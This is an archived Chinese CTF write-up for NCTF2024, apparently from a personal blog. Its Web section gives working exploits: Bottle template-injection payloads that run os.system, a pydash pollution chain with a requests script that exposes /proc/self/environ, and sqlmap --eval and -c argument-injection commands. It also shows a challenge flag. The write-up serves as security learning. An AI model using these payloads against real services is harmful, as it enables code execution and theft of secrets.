---
title: NCTF2024-WriteUp
author: HvAng
blog_name: HvAng's Nests
blog_url: https://hvang10.github.io/
source_url: https://hvang10.github.io/2025/03/23/NCTF2024-WriteUp
published_at: '2025-03-22'
archived_at: '2027-01-02'
category: 10-ctf-writeups
tags:
- Web-learn
summary: '放在最前面，laogong的wp Web ez_dash && ez_dash revenge复现 ''''''Hints: Flag在环境变量中''''''from typing import Optionalimport
  pydashimport bottle__forbidden_path__=[''__annota'
license: 版权归原作者所有
content_hash: sha256:ff5dfd78405e3417a89c30cda99b750c5a1bd0055eb3cc169d959171647419e4
---

> **原文标题**：NCTF2024-WriteUp
> **作者 / 博客**：HvAng（[HvAng's Nests](https://hvang10.github.io/)）
> **原文链接**：<https://hvang10.github.io/2025/03/23/NCTF2024-WriteUp>
> **发布日期**：2025-03-22 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

放在最前面，[laogong的wp](https://o1r4dlnbgzn.feishu.cn/docx/JtOBd2LZXocQQmxz099cuUTLnLh)

# Web

## ez_dash && ez_dash revenge复现

```py
'''
Hints: Flag在环境变量中
'''
from typing import Optional

import pydash
import bottle

__forbidden_path__=['__annotations__', '__call__', '__class__', '__closure__',
               '__code__', '__defaults__', '__delattr__', '__dict__',
               '__dir__', '__doc__', '__eq__', '__format__',
               '__ge__', '__get__', '__getattribute__',
               '__gt__', '__hash__', '__init__', '__init_subclass__',
               '__kwdefaults__', '__le__', '__lt__', '__module__',
               '__name__', '__ne__', '__new__', '__qualname__',
               '__reduce__', '__reduce_ex__', '__repr__', '__setattr__',
               '__sizeof__', '__str__', '__subclasshook__', '__wrapped__',
               "Optional","func","render",
               ]
__forbidden_name__=[
    "bottle"
]
__forbidden_name__.extend(dir(globals()["__builtins__"]))
# 这里会禁掉Python的所有内置函数

def setval(name:str, path:str, value:str)-> Optional[bool]:
    if name.find("__")>=0: return False
    for word in __forbidden_name__:
        if name==word:
            return False
    for word in __forbidden_path__:
        if path.find(word)>=0: return False
    obj=globals()[name]
    try:
        pydash.set_(obj,path,value)
    except:
        return False
    return True

@bottle.post('/setValue')
def set_value():
    name = bottle.request.query.get('name')
    path=bottle.request.json.get('path')
    if not isinstance(path,str):
        return "no"
    if len(name)>6 or len(path)>32:
        return "no"
    value=bottle.request.json.get('value')
    return "yes" if setval(name, path, value) else "no"

@bottle.get('/render')
def render_template():
    path=bottle.request.query.get('path')
    if path.find("{")>=0 or path.find("}")>=0 or path.find(".")>=0:
        return "Hacker"
    return bottle.template(path)
bottle.run(host='0.0.0.0', port=8000)
```

看前面的黑名单，预期解应该是打[pydash原型链污染](https://furina.org.cn/2023/12/18/prototype-pollution-in-pydash-ctf/)，但是没能参考上

非预期，打`Bottle模板注入`，上周`GHCTF2025`刚打过一次，但是过滤了`{}.`，可以绕一下`os.system()`
`%`开始可以**嵌入python代码执行**，`<%xxx%>`是嵌入代码块，因为页面没有回显需要重定向，然后文件包含读取(一开始犯病了，想访问`/render/1`，应该是没有读取权限？然后才想起了`include`)

```bash
/render?path=%getattr(__import__('os'), 'system')('env > 1')
/render?path=%include("1")
```

这里也可以通过`/render`路由**渲染当前路径下的文件**，`?path=1`

赛后再来学一下怎么实现**原型链污染**

```py
@bottle.get('/render')
def render_template():
    path=bottle.request.query.get('path')
    if len(path)>10:
        return "hacker"
    blacklist=["{","}",".","%","<",">","_"]
    for c in path:
        if c in blacklist:
            return "hacker"
    return bottle.template(path)
bottle.run(host='0.0.0.0', port=8000)
```

这里修复了非预期，为了深入学习一下，参考[深大爷Err0r233](https://err0r233.github.io/posts/32411.html)
我们本地是有下载`bottle`的，可以在`vscode`试着跟进源码看看`bottle`是怎么实现渲染的

具体原理得细读师傅的文章，这里直接提炼一下

`bottle.template`可以实现模板文件渲染，`template`的第一个参数`tpl`，如果含有`\n、{、%、$`的能够加入`TEMPLATES[tplid]`，后续能够直接渲染它，否则会将其作为模板的名字，尝试寻找对应的模板文件渲染，而它会根据`TEMPLATE_PATH`里去找到
`lookup = kwargs.pop('template_lookup', TEMPLATE_PATH`

这里因为过滤了`{}`，无法直接渲染，我们只能通过污染`TEMPLATE_PATH`实现任意文件读

`pydash.set_(obj,path,value)`是可以**修改对象属性**的

污染的效果是这样`setval.__globals__.bottle.TEMPLATE=['/proc/self']`

官方这样解释的`pydash不允许去修改__globals__属性`

`pydash`的版本是`8.0.5`(也可以通过非预期看一手)，因此不能够直接通过`__globals__`去获得`bottle`，在`pydash 5.1.2`版本中能够使用`__globals__`，但是高版本下已经被修复了，现在会报`access to restricted key __globals__`，因此要想办法绕过`restricted key`

可以发现该异常只有输入在`RESTRICTED_KEYS`**中的内容**时才会触发：

```py
#pydash.helpper
def _raise_if_restricted_key(key):
    if key in RESTRICTED_KEYS:
        raise KeyError(f"access to restricted key {key!r} is not allowed")
```

`RESTRICTED_KEYS = ("__globals__", "__builtins__")`

所以，可以通过`pydash`自己污染掉`RESTRICTED_KEYS`从而使用`globals`(这里是因为污染为空，就没有不允许修改`__globals__`的属性的限制了，之后就可以**自己修改**`__globals__`的属性了)

```json
POST /setValue?name=pydash

{
    "path":"helpers.RESTRICTED_KEYS",
    "value":[]
}
```

然后再污染`TEMPLATE_PATH`为`/proc/self`，我们即可通过`/render?path=environ`将环境变量渲染出来了

```json
POST /setValue?name=setval
{
    "path":"__globals__.bottle.TEMPLATE_PATH",
    "value":["/proc/self"]
}
```

```py
import requests

url = "http://39.106.16.204:20055/"
a1 = requests.post(url+"setValue?name=pydash",
                   json={"path": "helpers.RESTRICTED_KEYS", "value": []})

a2 = requests.post(url+"setValue?name=setval",
                   json={"path": "__globals__.bottle.TEMPLATE_PATH", "value": ["/proc/self"]})

a3 = requests.get(url+"render?path=environ")
print(a3.text)
```

## sqlmap-master

```py
from fastapi import FastAPI, Request
from fastapi.responses import FileResponse, StreamingResponse
import subprocess

app = FastAPI()

@app.get("/")
async def index():
    return FileResponse("index.html")

@app.post("/run")
async def run(request: Request):
    data = await request.json()
    url = data.get("url")

    if not url:
        return {"error": "URL is required"}

    command = f'sqlmap -u {url} --batch --flush-session'

    def generate():
        process = subprocess.Popen(
            command.split(),
            stdout=subprocess.PIPE,
            stderr=subprocess.STDOUT,
            shell=False
        )

        while True:
            output = process.stdout.readline()
            if output == '' and process.poll() is not None:
                break
            if output:
                yield output

    return StreamingResponse(generate(), media_type="text/plain")
```

关键在

```py
command = f'sqlmap -u {url} --batch --flush-session'
    def generate():
        process = subprocess.Popen(
            command.split(),
            stdout=subprocess.PIPE,
            stderr=subprocess.STDOUT,
            shell=False
        )
```

**shell=True参数会让subprocess.call接受字符串类型的变量作为命令，并调用shell去执行这个字符串，当shell=False是，subprocess.call只接受数组变量作为命令，并将数组的第一个元素作为命令，剩下的全部作为该命令的参数**

所以这里不能拼接命令执行了，`command.split()`，只能利用`sqlmap`的参数
`compose.yml`告诉我们`flag`在**环境变量**里面`FLAG`

emmmm，对`sqlmap`的参数不太了解，`--file-read`这些都不行
说实话，命令有点多，没翻到`--eval`

比赛结束后，找到一篇[wp](https://hadagaga.github.io/p/2024-nctf-%E4%B8%AA%E4%BA%BAwp/#sqlmap-master)学习一下
主要用到了两个参数，还要绕空格(不然参数会被分割)

```py
--eval：动态运行任意的 Python 代码
-c CONFIGFILE：从ini文件中加载选项
```

```sql
127.0.0.1 --eval eval("__import__('os').system('echo$IFS$FLAG>>114514')")
127.0.0.1 -c 114514
```

说实话，真不了解，不愧是**sqlmap-master**

那既然如此，`-c`能把文件带出来，我们为什么不直接读环境变量呢
`127.0.0.1 -c /proc/self/environ`

诶，看了一下出题人的[wp](https://exp10it.io/2025/03/nctf-2024-web-writeup/)，这道题很明显是有回显的啊，可以直接执行`env`
`127.0.0.1 --eval __import__('os').system('env')`

# Misc

## QRcode Reconstruction

经典二维码修复

![](./images/01.webp)

先自己涂上，然后把全部的纠错码擦掉

![](./images/02.webp)

选择

![](./images/03.webp)

然后开始**嗯猜flag**

![](./images/04.webp)

**NCTF{WeLc0mE_t0_Nctf_2024!!!}**
直接一把出

# Crypto

## Sign()

> 这是恢复互联网的密钥，密码是实时生成的三万个随机数。

emmmmm，这密码真难看

[一部分官方wp](https://crystaljiang232.github.io/nctf2024/)
